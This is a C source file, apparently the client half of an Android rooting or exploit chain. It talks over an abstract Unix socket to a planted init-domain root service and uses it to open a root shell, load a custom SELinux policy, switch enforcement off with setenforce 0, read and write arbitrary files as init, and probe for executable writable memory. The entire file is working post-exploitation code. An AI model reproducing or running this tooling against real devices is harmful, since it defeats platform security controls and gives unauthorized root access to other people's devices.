/*
 * kgsh4.c - client for the @dfks init-domain root service.
 *
 *   ./kgsh4 0            interactive shell via paths[0] (/system/bin/sh)
 *   ./kgsh4 0 id         run one command, then exit
 *   ./kgsh4 40           diagnostics (uid / tid / policy load / dmesg write)
 *
 * Selectors used by the chain:
 *   0x41  stream a local policy file to /sys/fs/selinux/load
 *   0x42  setenforce 0
 *   0x43  read a file as the init-domain server
 *   0x44  write a file as the init-domain server
 *   0x45  execmem probe (mprotect RX / RWX)
 *   0x46  read kernel log tail
 *
 * Reply protocol (see the stageJ payload header):
 *   exec failure  -> 2 bytes {0xEE, errno}
 *   diagnostics   -> 6 bytes {uid, tid, load_ok, load_errno, dmesg_errno, 0x4A}
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <poll.h>
#include <sys/socket.h>
#include <sys/un.h>

#define SOCK_NAME "dfks"

static int connect_srv(void)
{
    int s;
    struct sockaddr_un a;

    s = socket(AF_UNIX, SOCK_STREAM, 0);
    if (s < 0) { perror("socket"); return -1; }

    memset(&a, 0, sizeof(a));
    a.sun_family = AF_UNIX;
    a.sun_path[0] = 0;
    memcpy(a.sun_path + 1, SOCK_NAME, sizeof(SOCK_NAME) - 1);

    if (connect(s, (struct sockaddr *)&a,
                (socklen_t)(sizeof(sa_family_t) + 1 + sizeof(SOCK_NAME) - 1)) < 0) {
        fprintf(stderr, "connect(@%s): %s\n", SOCK_NAME, strerror(errno));
        fprintf(stderr, "hint: start the root service first\n");
        close(s);
        return -1;
    }
    return s;
}

int main(int argc, char **argv)
{
    int s, sel;
    unsigned char buf[65536];
    ssize_t n;

    if (argc < 2) {
        fprintf(stderr,
                "usage: %s <sel> [cmd...]\n"
                "  sel 0=/system/bin/sh 1=mksh 2=toybox 3=ls 4=/vendor/bin/sh 5=/system/xbin/su\n"
                "  sel 40 = diagnostics\n", argv[0]);
        return 2;
    }
    sel = (int)strtol(argv[1], NULL, 0);

    s = connect_srv();
    if (s < 0) return 1;

    if (write(s, &sel, 1) != 1) { perror("write sel"); close(s); return 1; }

    if (sel < 0x40) {
        if (argc > 2) {
            char cmd[1024];
            size_t cl = 0;
            for (int i = 2; i < argc && cl < sizeof(cmd) - 8; i++) {
                if (i > 2) cmd[cl++] = ' ';
                size_t l = strlen(argv[i]);
                if (cl + l > sizeof(cmd) - 8) l = sizeof(cmd) - 8 - cl;
                memcpy(cmd + cl, argv[i], l);
                cl += l;
            }
            cmd[cl++] = '\n';
            memcpy(cmd + cl, "exit\n", 5);
            cl += 5;
            if (write(s, cmd, cl) != (ssize_t)cl) { perror("write cmd"); close(s); return 1; }
        }
    }

    /* 0x41: stream a local policy file to the server's /sys/fs/selinux/load */
    if (sel == 0x41) {
        FILE *f;
        size_t got;
        unsigned total = 0;

        if (argc < 3) {
            fprintf(stderr, "usage: %s 0x41 <policyfile>\n", argv[0]);
            close(s);
            return 2;
        }
        f = fopen(argv[2], "rb");
        if (!f) { perror(argv[2]); close(s); return 1; }
        while ((got = fread(buf, 1, sizeof(buf), f)) > 0) {
            size_t off = 0;
            while (off < got) {
                ssize_t w = write(s, buf + off, got - off);
                if (w <= 0) { perror("write"); fclose(f); close(s); return 1; }
                off += (size_t)w;
            }
            total += (unsigned)got;
        }
        fclose(f);
        shutdown(s, SHUT_WR);
        printf("sent %u bytes\n", total);

        n = read(s, buf, 8);
        if (n >= 8 && buf[0] == 0x4B) {
            unsigned wrote = (unsigned)buf[4] | ((unsigned)buf[5] << 8) |
                             ((unsigned)buf[6] << 16) | ((unsigned)buf[7] << 24);
            printf("load: wrote=%u errno=%u (%s)\n", wrote, buf[1], strerror(buf[1]));
        } else {
            printf("load: no valid reply (n=%zd)\n", n);
        }
        close(s);
        return 0;
    }

    /* 0x46: read the kernel log tail */
    if (sel == 0x46) {
        while ((n = read(s, buf, sizeof(buf))) > 0)
            fwrite(buf, 1, (size_t)n, stdout);
        close(s);
        return 0;
    }

    /* 0x44: write a file as the init-domain server: kgsh4 0x44 <path> <content> */
    if (sel == 0x44) {
        char pb[1600];
        size_t pl = 0;

        if (argc < 3) {
            fprintf(stderr, "usage: %s 0x44 <path> [content]\n", argv[0]);
            close(s);
            return 2;
        }
        size_t l = strlen(argv[2]);
        if (l > 200) l = 200;
        memcpy(pb, argv[2], l); pl = l;
        pb[pl++] = '\0';
        if (argc > 3) {
            l = strlen(argv[3]);
            if (pl + l > sizeof(pb) - 1) l = sizeof(pb) - 1 - pl;
            memcpy(pb + pl, argv[3], l); pl += l;
        }
        if (write(s, pb, pl) != (ssize_t)pl) { perror("write"); close(s); return 1; }
        n = read(s, buf, 4);
        if (n >= 4 && buf[0] == 0x4D) {
            if (buf[2] == 0) printf("write %s = OK (%zu bytes)\n", argv[2], pl);
            else printf("write %s = FAIL errno=%u (%s)\n", argv[2], buf[2], strerror(buf[2]));
        } else {
            printf("write: no valid reply (n=%zd)\n", n);
        }
        close(s);
        return 0;
    }

    /* 0x45: execmem probe */
    if (sel == 0x45) {
        n = read(s, buf, 4);
        if (n >= 4 && buf[0] == 0x4E) {
            if (buf[1] == 0) printf("mprotect RX  = OK\n");
            else printf("mprotect RX  = FAIL errno=%u (%s)\n", buf[1], strerror(buf[1]));
            if (buf[2] == 0) printf("mprotect RWX = OK\n");
            else printf("mprotect RWX = FAIL errno=%u (%s)\n", buf[2], strerror(buf[2]));
        } else {
            printf("execmem: no valid reply (n=%zd)\n", n);
        }
        close(s);
        return 0;
    }

    /* 0x43: read a file as the init-domain server, stream content back */
    if (sel == 0x43) {
        char pb[256];
        size_t pl;

        if (argc < 3) {
            fprintf(stderr, "usage: %s 0x43 <path>\n", argv[0]);
            close(s);
            return 2;
        }
        pl = strlen(argv[2]);
        if (pl > 200) pl = 200;
        memcpy(pb, argv[2], pl);
        pb[pl++] = '\0';
        if (write(s, pb, pl) != (ssize_t)pl) { perror("write path"); close(s); return 1; }

        n = read(s, buf, sizeof(buf));
        if (n <= 0) {
            fprintf(stderr, "[read: no response]\n");
            close(s);
            return 1;
        }
        if (n >= 2 && buf[0] == 0xEE) {
            fprintf(stderr, "[open failed] errno=%u (%s)\n", buf[1], strerror(buf[1]));
            close(s);
            return 1;
        }
        fwrite(buf, 1, (size_t)n, stdout);
        while ((n = read(s, buf, sizeof(buf))) > 0)
            fwrite(buf, 1, (size_t)n, stdout);
        close(s);
        return 0;
    }

    /* 0x42: setenforce 0 (server domain must already be permissive) */
    if (sel == 0x42) {
        n = read(s, buf, 4);
        if (n >= 4 && buf[0] == 0x4C) {
            if (buf[1])
                printf("enforce open = FAIL errno=%u (%s)\n", buf[1], strerror(buf[1]));
            else if (buf[2] == 0)
                printf("setenforce 0 = OK\n");
            else
                printf("enforce write = FAIL errno=%u (%s)\n", buf[2], strerror(buf[2]));
        } else {
            printf("setenforce: no valid reply (n=%zd)\n", n);
        }
        close(s);
        return 0;
    }

    /* Read the first chunk: it may be an error or diagnostics reply. */
    n = read(s, buf, sizeof(buf));
    if (n <= 0) {
        fprintf(stderr, "[no response - connection closed, exec may have failed]\n");
        close(s);
        return 1;
    }

    if (n >= 2 && buf[0] == 0xEE) {
        fprintf(stderr, "[exec failed] errno=%u (%s)\n", buf[1], strerror(buf[1]));
        close(s);
        return 1;
    }

    if (sel == 0x40 && n >= 6 && buf[5] == 0x4A) {
        printf("uid      = %u\n", buf[0]);
        printf("tid      = %u\n", buf[1]);
        if (buf[2])
            printf("selinux load open = OK\n");
        else
            printf("selinux load open = DENIED errno=%u (%s)\n", buf[3], strerror(buf[3]));
        if (buf[4] == 0)
            printf("dmesg_restrict write = OK\n");
        else
            printf("dmesg_restrict write = FAIL errno=%u (%s)\n", buf[4], strerror(buf[4]));
        close(s);
        return 0;
    }

    fwrite(buf, 1, (size_t)n, stdout);
    fflush(stdout);

    /* Forward the rest of the stream. */
    if (argc > 2) {
        while ((n = read(s, buf, sizeof(buf))) > 0)
            fwrite(buf, 1, (size_t)n, stdout);
        close(s);
        return 0;
    }

    for (;;) {
        struct pollfd p[2];
        p[0].fd = 0; p[0].events = POLLIN;
        p[1].fd = s; p[1].events = POLLIN;
        int r = poll(p, 2, -1);
        if (r < 0) {
            if (errno == EINTR) continue;
            break;
        }
        if (p[1].revents & (POLLIN | POLLHUP)) {
            n = read(s, buf, sizeof(buf));
            if (n <= 0) break;
            fwrite(buf, 1, (size_t)n, stdout);
            fflush(stdout);
        }
        if (p[0].revents & POLLIN) {
            n = read(0, buf, sizeof(buf));
            if (n <= 0) break;
            if (write(s, buf, (size_t)n) != n) break;
        }
    }
    close(s);
    return 0;
}
